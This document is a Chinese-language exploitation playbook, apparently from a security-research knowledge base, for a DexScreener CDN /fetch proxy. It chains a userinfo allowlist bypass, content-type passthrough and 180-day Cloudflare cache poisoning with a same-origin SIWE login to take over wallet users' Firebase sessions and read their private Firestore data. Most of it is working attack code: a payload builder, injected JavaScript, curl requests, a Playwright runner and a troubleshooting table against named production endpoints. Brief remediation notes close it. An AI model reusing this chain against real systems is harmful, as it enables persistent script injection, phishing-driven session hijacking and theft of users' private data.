# cdn.dexscreener.com /fetch：品牌子域缓存持久脚本 → 同源 SIWE 会话夺取

## 0. 一句话

`GET https://cdn.dexscreener.com/fetch?src=<上游>` 是任意 HTTPS 取回代理，两个缺陷叠加成完整链路：

1. **白名单 userinfo 绕过**：`src=https://dd.dexscreener.com@<真实主机>/<path>`，校验看到品牌域，实际连 `@` 后主机；
2. **content-type + body 原样透传**：不加 CSP / Content-Disposition / X-Content-Type-Options，`text/html` 里的 `<script>` 在 `cdn.dexscreener.com` 同源真实执行；
3. **CF 边缘缓存**：上游不返回 `Set-Cookie` 时，响应按 `cache-control: public, max-age=15552000` 被缓存（第二次起 `cf-cache-status: HIT`），payload 持久可重复投递。

脚本在品牌源上调用生产 SIWE callable（`verifyMessage` 不校验 domain/uri/chainId，CORS 反射任意 Origin），受害者钱包批准一次 `personal_sign` 后即换到其 Firebase ID token，再以 Bearer 读其私有 Firestore 文档。

> 与同入口其它条目的分工（同 `/fetch?src=`，不同利用面，别写重复）：
> - `dexscreener-cdn-fetch-contenttype-passthrough-sameorigin-scr`：只到「脚本执行 + 父域 cookie 注入」，走 cookie/CORS 路线**未**构成会话劫持（阴性记录）；
> - `cloudflare-worker-fetch-白名单-userinfo-绕过-品牌子域缓存化-text-html`：只到「缓存化脚本注入」；
> - `dexscreener-cdn-fetch-response-header-reflection-set-cookie`：响应头面；
> - `dexscreener-cdn-fetch-refresh-header-open-redirect`：跳转面；
> - `dexscreener-cdn-fetch-persistent-serviceworker-scope-root`：Service Worker scope 面；
> - `dexscreener-siwe-verifymessage-no-domain-binding-cors-fireba`：跨站 SIWE 换 token；
> - **本条 = 缓存持久品牌源脚本 + 同源 SIWE + Firestore 读取的端到端闭环**（含匿名 403 阴性对照）。

## 1. 前置条件

1. `/fetch?src=` 白名单按字符串/后缀校验（userinfo 有效）。若按解析后 host 校验，本招不成立。
2. 一个**不返回 Set-Cookie** 的公网 HTTPS 端点承载 HTML+JS。最省事：`httpbun.com/base64/<urlsafe_base64(html)>`（按内容猜 MIME，HTML → text/html）。`postman-echo.com/response-headers` 会 `Set-Cookie: sails.sid`，导致 CF 不缓存（DYNAMIC），只能实时代理。
3. 受害者**顶层导航**打开该 `cdn.dexscreener.com/fetch?...` 链接。
4. 受害者装有 EIP-1193 钱包（MetaMask 等），并批准一次 `personal_sign`。
5. 全程直连：`curl --noproxy '*'`、Python `requests` 设 `trust_env=False`、Chromium `--no-proxy-server`。平台/系统代理会改写响应头，制造假阴性。

## 2. 构建可缓存 payload URL

```python
# build_url.py
import base64, urllib.parse

HTML = r"""<!doctype html><meta charset=utf-8><body>
<script>
(async () => {
  const R = {};
  const CF   = 'https://us-central1-dex-screener-16543.cloudfunctions.net';
  const PROJ = 'dex-screener-16543';
  const KEY  = '<PUBLIC_WEB_API_KEY>'; // 主站前端 bundle 里的公开 web api key（非密钥）
  const post = (u, b, h={}) => fetch(u, {method:'POST',
        headers:{'Content-Type':'application/json', ...h}, body: JSON.stringify(b)});
  try {
    const eth = window.ethereum; if (!eth) throw new Error('no wallet');
    const [addr] = await eth.request({method:'eth_requestAccounts'});

    // 1) 匿名取 nonce（CORS 反射本页 Origin）
    const nr = await post(CF + '/getNonce', {data:{publicAddress: addr}});
    const nonce = (await nr.json()).result.nonce;

    // 2) EIP-4361 消息：domain/URI 都写成本页品牌子域
    const msg = `${location.host} wants you to sign in with your Ethereum account:\n${addr}\n\nSign in\n\nURI: ${location.origin}\nVersion: 1\nChain ID: 1\nNonce: ${nonce}\nIssued At: ${new Date().toISOString()}`;
    const hex = '0x' + [...new TextEncoder().encode(msg)]
        .map(b => b.toString(16).padStart(2, '0')).join('');
    const sig = await eth.request({method:'personal_sign', params:[hex, addr]});

    // 3) 用签名换 Firebase custom token
    const vr = await post(CF + '/verifyMessage', {data:{message: msg, signature: sig}});
    const authToken = (await vr.json()).result.authToken;

    // 4) custom token → ID token
    const ir = await post('https://identitytoolkit.googleapis.com/v1/accounts:signInWithCustomToken?key=' + KEY,
                          {token: authToken, returnSecureToken: true});
    const {idToken, localId} = await ir.json();

    // 5) 以受害者登录态读私有集合
    const qr = await post(
      `https://firestore.googleapis.com/v1/projects/${PROJ}/databases/(default)/documents:runQuery`,
      {structuredQuery:{from:[{collectionId:'alerts'}],
        where:{fieldFilter:{field:{fieldPath:'userId'}, op:'EQUAL',
                            value:{stringValue: localId}}}, limit:5}},
      {Authorization: 'Bearer ' + idToken});
    R.alerts = await qr.json();
    R.ok = true;
  } catch (e) { R.err = String(e); }
  window.__RESULT = R;
})();
</script>"""

def build_url(html: str) -> str:
    b64 = base64.urlsafe_b64encode(html.encode()).decode().rstrip("=")
    upstream = "httpbun.com/base64/" + b64          # 无 Set-Cookie，可被 CF 缓存
    src = "https://dd.dexscreener.com@" + upstream   # userinfo 白名单绕过
    return "https://cdn.dexscreener.com/fetch?src=" + urllib.parse.quote(src, safe="")

print(build_url(HTML))
```

## 3. 第一步：白名单绕过 + content-type 透传（curl 判据）

```
GET /fetch?src=https%3A%2F%2Fdd.dexscreener.com%40postman-echo.com%2Fresponse-headers%3FContent-Type%3Dtext%2Fhtml%26x%3D%3Cscript%3Ewindow.__zq%3Dlocation.origin%3C%2Fscript%3E HTTP/2
Host: cdn.dexscreener.com
```

实测：

```
HTTP/2 200
content-type: text/html; charset=utf-8
cache-control: public, max-age=15552000
cf-cache-status: DYNAMIC
(无 content-security-policy / content-disposition / x-content-type-options / x-frame-options)
```

判据：200 + `content-type` 跟随上游 + 无 CSP/下载头/`nosniff`。此处 DYNAMIC 是因为上游带了 `Set-Cookie`，不是缺陷不成立。

## 4. 第二步：缓存持久化（关键判据）

用第 2 节的 `build_url()` 得到 URL，连续请求两次：

```
GET /fetch?src=https%3A%2F%2Fdd.dexscreener.com%40httpbun.com%2Fbase64%2F<base64> HTTP/2
Host: cdn.dexscreener.com
```

实测第 2 次：

```
HTTP/2 200
cf-cache-status: HIT
age: 15            # 再取为 17
cache-control: public, max-age=15552000     # ≈180 天
body 逐字含自建 marker
```

判据：**必须看到 HIT + age + 长 max-age + body 里的自建 marker**。DYNAMIC/MISS 反复出现说明上游带 `Set-Cookie` 或 `Cache-Control: no-store`，换上游。

## 5. 第三步：浏览器顶层执行

```python
from playwright.sync_api import sync_playwright
import sys

url = sys.argv[1]
with sync_playwright() as p:
    b = p.chromium.launch(headless=True, args=['--no-proxy-server'])
    pg = b.new_page()
    pg.goto(url, wait_until='domcontentloaded')     # 必须顶层导航
    print(pg.evaluate("({o:location.origin, ct:document.contentType, r:window.__RESULT})"))
    b.close()
```

实测：`location.origin='https://cdn.dexscreener.com'`、`document.contentType='text/html'`、`window.__RESULT` 被脚本填充。

测试环境无真实钱包扩展时，可先 `add_init_script` 注入 mock EIP-1193 provider（自控测试钱包预签名）。**注意**：这一步是模拟，真实场景中钱包弹窗会显示 `cdn.dexscreener.com`（结构性推断），这是诱导受害者签名的关键。

## 6. 第四步：同源 SIWE → ID token → 私有 Firestore

页面内依次：

| 步骤 | 请求 | 期望回显 |
|---|---|---|
| 取 nonce | `POST https://us-central1-dex-screener-16543.cloudfunctions.net/getNonce`，体 `{data:{publicAddress}}` | 200；`access-control-allow-origin` 反射 `https://cdn.dexscreener.com`；`result.nonce` |
| 签名 | `window.ethereum.request({method:'personal_sign', params:[hex(msg), addr]})` | 65 字节签名；`originAtSign='https://cdn.dexscreener.com'` |
| 换 custom token | `POST .../verifyMessage`，体 `{data:{message, signature}}` | 200；`result.success=true`，`result.authToken` |
| 换 ID token | `POST https://identitytoolkit.googleapis.com/v1/accounts:signInWithCustomToken?key=<公开 web api key>`，体 `{token, returnSecureToken:true}` | 200；`idToken`；claims `sub=<该钱包 uid>`、`aud=dex-screener-16543`、`sign_in_provider=custom` |
| 读私有数据 | `POST https://firestore.googleapis.com/v1/projects/dex-screener-16543/databases/(default)/documents:runQuery`，`Authorization: Bearer <idToken>`，体 `{structuredQuery:{from:[{collectionId:'alerts'}], where:{fieldFilter:{field:{fieldPath:'userId'},op:'EQUAL',value:{stringValue: uid}}}, limit:5}}` | 200，返回该 uid 的 `alerts/*` 私有文档 |

**阴性对照（必做）**：同一 Firestore 请求去掉 `Authorization` → `403 PERMISSION_DENIED "Missing or insufficient permissions."`。有对照才排除「集合本来就公开」。

品牌源边界：该 origin 的 `document.cookie=''`、`indexedDB.databases()=[]` —— 脚本读不到 cookie/IndexedDB，登录态**只能**靠一次钱包签名换取。这既是本链的成立条件，也是它的社会工程成本。

## 7. 常见失败原因

| 现象 | 原因 |
|---|---|
| `/fetch` 400/403 | 白名单按解析后 host 校验，userinfo 无效；改试 `#`/`?`/开放重定向跟随等原语 |
| 页面显示一堆带引号的 JSON | 上游没把 Content-Type 设成 `text/html`，浏览器按纯文本解析 |
| 变成下载 / 脚本不执行 | 上游或代理带了 `Content-Disposition: attachment`、CSP、`X-Content-Type-Options: nosniff` |
| `cf-cache-status` 一直是 DYNAMIC | 上游返回 `Set-Cookie`（postman-echo 的 sails.sid）或 `no-store`；换 httpbun |
| `location.origin` 是上游域 | 没走 `/fetch?src=`，或跟着 302 跳走了 |
| getNonce fetch TypeError | ACAO 未反射该 Origin；确认从品牌源页面发起，不是从本地文件 |
| verifyMessage 返回失败 | 消息字段与后端预期不符（nonce 过期、地址大小写、SIWE 段落格式） |
| signInWithCustomToken 400 | API key 与项目不匹配 / custom token 已用过 |
| 带 token 仍 403 | Firestore 规则要求额外 claim（如 email_verified）；换一个真正完成过 SIWE 的账号复测 |
| 钱包弹窗显示攻击者域 | 签名页不在 `/fetch` URL 上，或发生跨域跳转 |

## 8. 影响与边界

- **成立**：品牌子域上持久（180 天缓存）、可重复投递的任意脚本注入；同源 SIWE 换会话；读取该钱包账户下的私有数据（alerts / watchlists 等）。
- **需要一次用户交互**：钱包弹窗批准 `personal_sign`。品牌域 origin 显示是核心欺骗点。
- **不成立的面**：主站 `dexscreener.com` 不受脚本影响（不同 origin，cookie 域隔离，CORS 挡住 CMS 接口）；`/fetch` 不转发客户端 Cookie 到上游，无法直接外带。
- **测试纪律**：只用自控钱包 / 自控账号；读到的数据仅限自建文档；用后 DELETE 清理并读回验证（GET→403、runQuery 0 条）。

## 9. 修复要点

1. `/fetch` 响应统一 `Content-Type: application/octet-stream` + `Content-Disposition: attachment` + `X-Content-Type-Options: nosniff` + `Content-Security-Policy: default-src 'none'; sandbox`；
2. 白名单按**解析后的 host** 精确校验（userinfo 绕过）；
3. 带用户可控响应的路径强制 `Cache-Control: no-store`，避免边缘缓存持久化；
4. 用户/第三方内容隔离到独立 registrable domain；
5. SIWE 服务端必须校验 `domain` / `uri` / `chainId`，CORS 不反射任意 Origin；
6. Firestore 规则不要只按 `userId` 字段过滤，需服务端绑定 uid。